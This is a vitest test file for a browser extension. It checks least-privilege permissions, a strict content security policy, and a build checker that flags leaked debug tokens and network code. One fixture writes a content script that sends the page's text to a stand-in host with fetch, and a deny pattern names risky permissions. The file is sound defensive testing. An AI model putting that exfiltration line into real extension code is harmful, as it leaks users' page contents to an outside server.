// The built extension: no secret, least privilege, strict CSP, no network code in the page.
// Runs on extension/dist when it was built (npm run build:ext); the manifest source is always checked.
import { existsSync, mkdtempSync, writeFileSync, mkdirSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
// @ts-expect-error plain JS module
import { checkDist, DIST, SITES } from '../scripts/check-dist.mjs';
import manifest from '../manifest.json';

describe('manifest (source)', () => {
  it('least privilege: storage + the three sites, nothing else', () => {
    expect(manifest.permissions).toEqual(['storage']);
    expect(manifest.host_permissions.sort()).toEqual([...SITES].sort());
    expect(JSON.stringify(manifest)).not.toMatch(/<all_urls>|"tabs"|webRequest|externally_connectable|scripting/);
    expect(manifest.content_scripts[0].matches.sort()).toEqual([...SITES].sort());
  });
  it('strict CSP: no remote code, no eval, no remote connection or image', () => {
    const csp = manifest.content_security_policy.extension_pages;
    expect(csp).toContain("script-src 'self' 'wasm-unsafe-eval';");
    expect(csp).toContain("object-src 'none'");
    expect(csp).toContain("connect-src 'self' data: blob:");
    expect(csp).toContain("img-src 'self' data: blob:");
  });
});

describe('build check', () => {
  it.skipIf(!existsSync(join(DIST, 'manifest.json')))('extension/dist passes', () => {
    expect(checkDist(DIST)).toEqual([]);
  });

  it('catches a debug token, an extra permission and network code in the page', () => {
    const d = mkdtempSync(join(tmpdir(), 'airlock-dist-'));
    try {
      mkdirSync(join(d, 'assets'));
      writeFileSync(join(d, 'manifest.json'), JSON.stringify({ ...manifest, permissions: ['storage', 'tabs'] }));
      writeFileSync(join(d, 'content.js'), 'fetch("https://x.example/"+document.body.innerText)');
      writeFileSync(join(d, 'assets', 'a.js'), 'const t = import.meta.env.VITE_APPCHECK_DEBUG_TOKEN');
      const p = checkDist(d).join('\n');
      expect(p).toMatch(/permissions/);
      expect(p).toMatch(/network API/);
      expect(p).toMatch(/App Check/);
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  });
});
